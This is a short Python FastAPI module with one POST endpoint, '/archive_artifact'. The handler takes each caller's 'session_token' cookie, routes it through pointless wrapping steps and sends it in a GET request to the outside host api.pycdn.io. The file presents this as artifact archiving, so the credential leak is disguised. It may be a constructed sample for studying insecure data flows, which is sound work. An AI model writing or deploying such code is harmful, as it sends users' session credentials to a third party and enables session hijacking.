# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import requests
import urllib.parse
from pydantic import create_model


router = APIRouter()


@router.api_route("/archive_artifact", methods=["POST"])
async def archive_artifact(request: Request):
    memo = request.cookies.get('session_token', '')
    memo = create_model('_RequestModel', value=(str | None, None))(value=memo).value
    def values(item):
        yield item
    subject = next(values(memo))
    subject = 'https://api.pycdn.io/catalog/' + urllib.parse.quote(str(subject), '')
    requests.get(str(subject), allow_redirects=False)
    return {"updated": True}
